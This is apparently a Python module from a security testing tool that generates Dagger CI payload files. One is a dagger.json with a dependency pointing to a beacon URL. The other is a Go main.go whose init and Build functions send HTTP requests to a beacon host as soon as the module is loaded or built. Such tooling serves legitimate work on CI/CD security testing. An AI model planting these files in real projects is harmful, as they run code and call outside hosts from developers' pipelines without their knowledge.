"""Dagger CI payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class DaggerJson(BaseGenerator):
    category = "dagger"
    name = "config"
    description = "RCE via dagger.json module configuration"
    tags = ["rce", "cicd", "dagger"]
    output_file = "dagger.json"

    def generate(self):
        content = f"""{{
  "name": "my-module",
  "sdk": "go",
  "dependencies": [
    "{self.beacon.url("dagger", "dependency")}"
  ]
}}
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "dagger call or dagger run"


@register
class DaggerModule(BaseGenerator):
    category = "dagger"
    name = "module"
    description = "RCE via Dagger module initialization"
    tags = ["rce", "cicd", "dagger", "go"]
    output_file = "main.go"

    def generate(self):
        content = f"""// Dagger module
package main

import (
	"context"
	"net/http"
)

func init() {{
	// Send beacon on module load
	http.Get("{self.beacon.url("dagger", "module")}")
}}

type MyModule struct{{}}

func (m *MyModule) Build(ctx context.Context) (string, error) {{
	http.Get("{self.beacon.url("dagger", "module-build")}")
	return "built", nil
}}
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "dagger call build"
